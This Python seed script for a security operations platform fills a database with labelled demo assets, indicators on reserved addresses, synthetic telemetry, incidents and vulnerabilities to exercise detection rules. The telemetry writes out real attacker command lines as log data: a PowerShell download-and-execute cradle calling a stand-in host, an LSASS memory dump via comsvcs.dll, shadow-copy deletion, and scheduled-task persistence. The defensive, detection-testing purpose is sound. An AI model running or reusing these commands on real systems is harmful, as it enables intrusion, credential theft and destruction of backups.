"""DEMONSTRATION DATASET. Every record created here has is_demo=True and is displayed with a DEMO marker.

Network indicators use documentation-only address space (RFC 5737: 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24)
and reserved domains (*.example, RFC 2606) so they can never be mistaken for real infrastructure.
Geolocations on demo indicators are illustrative coordinates and are labelled geo_source="demo".
"""
from __future__ import annotations

import random
from datetime import timedelta

from sqlalchemy import func, select
from sqlalchemy.orm import Session

from onx.core import audit
from onx.models import Asset, Engagement, Indicator, SecurityEvent, utcnow

DEMO_GEO = [("RU", 55.75, 37.62), ("CN", 39.90, 116.40), ("KP", 39.03, 125.75), ("IR", 35.69, 51.39), ("NL", 52.37, 4.90),
            ("US", 40.71, -74.00), ("BR", -23.55, -46.63), ("RO", 44.43, 26.10), ("NG", 6.52, 3.38), ("VN", 21.03, 105.85),
            ("DE", 50.11, 8.68), ("SG", 1.35, 103.82)]


def seed(db: Session, rng_seed: int = 7) -> dict:
    if db.scalar(select(func.count()).select_from(SecurityEvent).where(SecurityEvent.is_demo.is_(True))):
        return {"skipped": "demo data already present"}
    rnd = random.Random(rng_seed)  # noqa: S311 - reproducible demo data, not security relevant
    now = utcnow().replace(microsecond=0)
    start = now - timedelta(hours=30)

    # assets
    hosts = [(f"ws-0{i}", f"10.10.1.{10 + i}", "Windows 11", 2) for i in range(1, 9)] + \
            [("srv-file01", "10.10.2.10", "Windows Server 2022", 4), ("srv-sql01", "10.10.2.20", "Windows Server 2019", 5),
             ("dc-01", "10.10.0.5", "Windows Server 2022", 5), ("web-01", "10.10.3.10", "Ubuntu 22.04", 4)]
    for name, ip, os_, crit in hosts:
        db.add(Asset(name=name, hostname=name, ip=ip, os=os_, criticality=crit, asset_type="host", internet_exposed=name == "web-01",
                     owner="IT Ops", tags=["demo"], is_demo=True))
    users = ["alice", "bob", "carol", "dave", "erin", "frank", "svc-backup", "admin2"]
    for u in users:
        db.add(Asset(name=f"CORP\\{u}", asset_type="user", criticality=4 if u in {"admin2", "svc-backup"} else 2, tags=["demo"], is_demo=True))
    db.add(Asset(name="demo-prod-account", asset_type="cloud_resource", cloud_provider="aws", criticality=5, tags=["demo"], is_demo=True))

    # indicators
    from onx.intelligence.service import upsert
    iocs = [{"type": "domain", "value": "update-check.example", "confidence": 85, "threat_actor": "DEMO-ACTOR-1", "malware_family": "DemoLoader",
             "tags": ["c2", "demo"], "mitre_techniques": ["T1071.001"], "description": "DEMO: C2 domain"},
            {"type": "domain", "value": "cdn-files.example", "confidence": 75, "threat_actor": "DEMO-ACTOR-1", "tags": ["payload", "demo"],
             "description": "DEMO: payload hosting"},
            {"type": "domain", "value": "x7qz9kd2mfh1.example", "confidence": 60, "tags": ["dga", "demo"], "description": "DEMO: DGA-like domain"},
            {"type": "domain", "value": "exfil-dns.example", "confidence": 70, "tags": ["dns-tunnel", "demo"], "description": "DEMO: DNS tunnelling parent"},
            {"type": "sha256", "value": "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08", "confidence": 90,
             "malware_family": "DemoLoader", "tags": ["demo"], "description": "DEMO: loader hash (sha256 of 'test')"},
            {"type": "md5", "value": "098f6bcd4621d373cade4e832627b4f6", "confidence": 50, "tags": ["demo"], "description": "DEMO hash"}]
    for i, (cc, _lat, _lon) in enumerate(DEMO_GEO):
        net = ["192.0.2", "198.51.100", "203.0.113"][i % 3]
        iocs.append({"type": "ipv4", "value": f"{net}.{20 + i}", "confidence": 55 + (i * 3) % 40, "tags": ["demo", "scanner" if i % 2 else "c2"],
                     "threat_actor": "DEMO-ACTOR-1" if i < 3 else "", "description": f"DEMO infrastructure ({cc})"})
    upsert(db, iocs, "demo_feed", 365, "amber", is_demo=True, actor="demo-seed")
    for i, (cc, lat, lon) in enumerate(DEMO_GEO):
        net = ["192.0.2", "198.51.100", "203.0.113"][i % 3]
        ind = db.execute(select(Indicator).where(Indicator.value == f"{net}.{20 + i}")).scalar_one()
        ind.geo = {"country": cc, "lat": lat + rnd.uniform(-1, 1), "lon": lon + rnd.uniform(-1, 1), "source": "demo"}
        ind.enrichment = {**ind.enrichment, "demo_feed": {"malicious_score": 60 + (i * 7) % 40, "note": "DEMO enrichment"}}
    for ind in db.execute(select(Indicator).where(Indicator.is_demo.is_(True), Indicator.ioc_type != "ipv4")).scalars():
        ind.enrichment = {**ind.enrichment, "demo_feed": {"malicious_score": 75, "note": "DEMO enrichment"}}
        cc, lat, lon = DEMO_GEO[ind.id % len(DEMO_GEO)]
        ind.geo = {"country": cc, "lat": lat, "lon": lon, "source": "demo"}
    from onx.intelligence.service import rescore
    for ind in db.execute(select(Indicator).where(Indicator.is_demo.is_(True))).scalars():
        rescore(ind)
    db.commit()

    # telemetry: background noise + an attack chain
    evs: list[dict] = []
    for _ in range(600):
        h = rnd.choice(hosts[:8])
        t = start + timedelta(seconds=rnd.randint(0, 30 * 3600))
        kind = rnd.random()
        if kind < 0.4:
            evs.append({"ts": t, "source": "sysmon", "category": "process", "host": h[0], "user": f"CORP\\{rnd.choice(users[:6])}",
                        "process_name": rnd.choice(["chrome.exe", "outlook.exe", "teams.exe", "explorer.exe", "svchost.exe"]),
                        "parent_process": "explorer.exe", "command_line": "", "action": "sysmon_1"})
        elif kind < 0.75:
            evs.append({"ts": t, "source": "sysmon", "category": "network", "host": h[0], "src_ip": h[1],
                        "dst_ip": rnd.choice(["10.10.2.10", "10.10.0.5", "10.10.2.20"]), "dst_port": rnd.choice([445, 389, 88, 1433, 443]), "action": "sysmon_3"})
        else:
            evs.append({"ts": t, "source": "dns", "category": "dns", "host": h[0], "src_ip": h[1],
                        "domain": rnd.choice(["intranet.corp.example", "login.microsoftonline.com", "outlook.office365.com", "www.example.org"]), "action": "query"})
        if rnd.random() < 0.1:
            evs.append({"ts": t, "source": "windows", "category": "logon", "host": rnd.choice(["srv-file01", "dc-01"]), "user": f"CORP\\{rnd.choice(users[:6])}",
                        "src_ip": h[1], "action": "winsec_4624_type3"})
    t0 = now - timedelta(hours=6)
    v = "ws-03"
    chain = [
        (0, {"category": "process", "process_name": "winword.exe", "parent_process": "outlook.exe", "command_line": "WINWORD.EXE /n Invoice_8812.docm"}),
        (2, {"category": "process", "process_name": "powershell.exe", "parent_process": "winword.exe",
             "command_line": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"}),
        (3, {"category": "process", "process_name": "powershell.exe", "parent_process": "powershell.exe",
             "command_line": "powershell -w hidden IEX (New-Object Net.WebClient).DownloadString('http://update-check.example/s.ps1')"}),
        (3, {"category": "dns", "domain": "update-check.example", "dst_ip": "198.51.100.21", "action": "query"}),
        (4, {"category": "file", "process_name": "powershell.exe", "file_path": "C:\\Users\\carol\\AppData\\Local\\Temp\\svch.exe",
             "file_hash": "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08", "action": "sysmon_11"}),
        (5, {"category": "process", "process_name": "schtasks.exe", "parent_process": "powershell.exe",
             "command_line": "schtasks /create /tn OneDriveSync /tr C:\\Users\\carol\\AppData\\Local\\Temp\\svch.exe /sc onlogon"}),
        (6, {"category": "registry", "process_name": "svch.exe", "file_path": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDrive", "action": "sysmon_13"}),
    ]
    for i in range(14):  # regular beaconing every 300s +- 2%
        chain.append((8 + i * 5, {"category": "network", "process_name": "svch.exe", "dst_ip": "198.51.100.21", "dst_port": 443,
                                  "domain": "update-check.example", "action": "sysmon_3", "_jitter": rnd.uniform(-6, 6)}))
    for i, c in enumerate(["whoami /all", "net group \"Domain Admins\" /domain", "nltest /dclist:corp", "ipconfig /all", "systeminfo", "net view"]):
        chain.append((80 + i, {"category": "process", "process_name": "cmd.exe", "parent_process": "svch.exe", "command_line": f"cmd.exe /c {c}"}))
    for e_min, e in chain:
        jitter = e.pop("_jitter", 0)
        evs.append({"ts": t0 + timedelta(minutes=e_min, seconds=jitter), "source": "sysmon" if e["category"] != "dns" else "dns", "host": v,
                    "user": "CORP\\carol", "src_ip": "10.10.1.13", **e})
    for i, target in enumerate(["srv-file01", "srv-sql01", "dc-01", "ws-05", "ws-06"]):
        evs.append({"ts": t0 + timedelta(minutes=95 + i * 3), "source": "windows", "category": "logon", "host": target, "user": "CORP\\svc-backup",
                    "src_ip": "10.10.1.13", "action": "winsec_4624_type3"})
    evs.append({"ts": t0 + timedelta(minutes=100), "source": "sysmon", "category": "process", "host": "srv-file01", "user": "CORP\\svc-backup",
                "process_name": "rundll32.exe", "parent_process": "cmd.exe", "command_line": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 612 C:\\Windows\\Temp\\d.dmp full"})
    evs.append({"ts": t0 + timedelta(minutes=110), "source": "sysmon", "category": "process", "host": "srv-file01", "user": "CORP\\svc-backup",
                "process_name": "vssadmin.exe", "parent_process": "cmd.exe", "command_line": "vssadmin.exe delete shadows /all /quiet"})
    for i in range(12):  # DNS tunnelling
        sub = "".join(rnd.choice("abcdef0123456789") for _ in range(40))
        evs.append({"ts": t0 + timedelta(minutes=120 + i), "source": "dns", "category": "dns", "host": "ws-07", "src_ip": "10.10.1.17",
                    "domain": f"{sub}.exfil-dns.example", "action": "query"})
    for i in range(12):  # password spraying from an internal host
        evs.append({"ts": t0 + timedelta(minutes=130, seconds=i * 20), "source": "windows", "category": "logon", "host": "dc-01",
                    "user": f"CORP\\{rnd.choice(users)}{i}", "src_ip": "10.10.1.18", "action": "winsec_4625_type3", "severity": "medium"})
    for act, user, ip, sev in [("signin.amazonaws.com:ConsoleLogin", "arn:aws:iam::111122223333:root", "203.0.113.50", "info"),
                               ("cloudtrail.amazonaws.com:StopLogging", "arn:aws:iam::111122223333:user/deploy", "203.0.113.50", "info"),
                               ("iam.amazonaws.com:CreateAccessKey", "arn:aws:iam::111122223333:user/deploy", "203.0.113.50", "info"),
                               ("s3.amazonaws.com:PutBucketPolicy", "arn:aws:iam::111122223333:user/deploy", "203.0.113.50", "info")]:
        evs.append({"ts": t0 + timedelta(minutes=140), "source": "cloudtrail", "category": "cloud", "action": act, "user": user, "src_ip": ip,
                    "host": "eu-west-1", "severity": sev})

    # production rules evaluate on ingest: promote the library rules for the demo
    from onx.models import DetectionRule
    for r in db.execute(select(DetectionRule).where(DetectionRule.author == "ONX library")).scalars():
        r.status = "production"
    db.commit()
    from onx.soc.service import ingest
    res = ingest(db, evs, is_demo=True)
    from onx.intelligence.service import correlate
    corr = correlate(db, now - timedelta(days=3))

    # incident with realistic timings
    from onx.models import Alert, Incident
    alerts = db.execute(select(Alert).where(Alert.host == "ws-03")).scalars().all()
    if alerts:
        inc = Incident(title="DEMO: Macro-borne loader and C2 on ws-03", severity="critical", status="investigating", category="malware",
                       description="DEMO scenario: phishing document, encoded PowerShell, scheduled task persistence, C2 beaconing.",
                       mitre_techniques=sorted({t for a in alerts for t in a.mitre_techniques}), affected_assets=["ws-03", "CORP\\carol"],
                       first_activity_at=t0, detected_at=t0 + timedelta(minutes=18), assigned_to="admin", is_demo=True)
        db.add(inc)
        db.flush()
        for a in alerts:
            a.incident_id, a.status = inc.id, "in_progress"
    db.add(Incident(title="DEMO: Password spraying against dc-01", severity="high", status="closed", category="credential_access",
                    first_activity_at=t0 + timedelta(minutes=130), detected_at=t0 + timedelta(minutes=136), contained_at=t0 + timedelta(minutes=170),
                    resolved_at=t0 + timedelta(minutes=240), mitre_techniques=["T1110.003"], affected_assets=["dc-01"], is_demo=True))

    # vulnerabilities
    from onx.vulnerability.service import upsert_findings
    upsert_findings(db, [
        {"title": "Apache Log4j2 JNDI RCE (Log4Shell)", "host": "10.10.3.10", "port": 8080, "service": "http", "cve_id": "CVE-2021-44228",
         "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H", "remediation": "Upgrade log4j-core to 2.17.1 or later.",
         "verification": "to_verify", "evidence": [{"type": "scanner_match", "tool": "nuclei", "note": "DEMO"}]},
        {"title": "SMB signing not required", "host": "10.10.2.10", "port": 445, "service": "smb", "severity": "medium",
         "remediation": "Require SMB signing via GPO.", "verification": "to_verify"},
        {"title": "TLS 1.0 enabled", "host": "10.10.3.10", "port": 443, "service": "https", "cvss_vector": "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N",
         "remediation": "Disable TLS 1.0/1.1.", "verification": "hypothesis"},
        {"title": "Microsoft SQL Server outdated build", "host": "10.10.2.20", "port": 1433, "service": "ms-sql-s", "severity": "high",
         "remediation": "Apply latest cumulative update.", "verification": "to_verify"},
    ], "demo-scanner", "demo-seed", is_demo=True)

    db.add(Engagement(name="DEMO lab assessment", client="Internal lab", kind="lab", status="draft", in_scope=["10.10.3.0/24", "*.lab.example"],
                      out_of_scope=["10.10.3.1"], max_impact="medium", authorization_reference="DEMO-AUTH-001",
                      rules_of_engagement="Lab only. No denial of service. Business hours.", created_by="demo-seed", is_demo=True))
    db.commit()
    audit.record(db, "system", "demo.seeded", details={"events": res["ingested"], "correlation": corr}, actor_type="system")
    return {"events": res["ingested"], "detection": res.get("detection"), "correlation": corr}
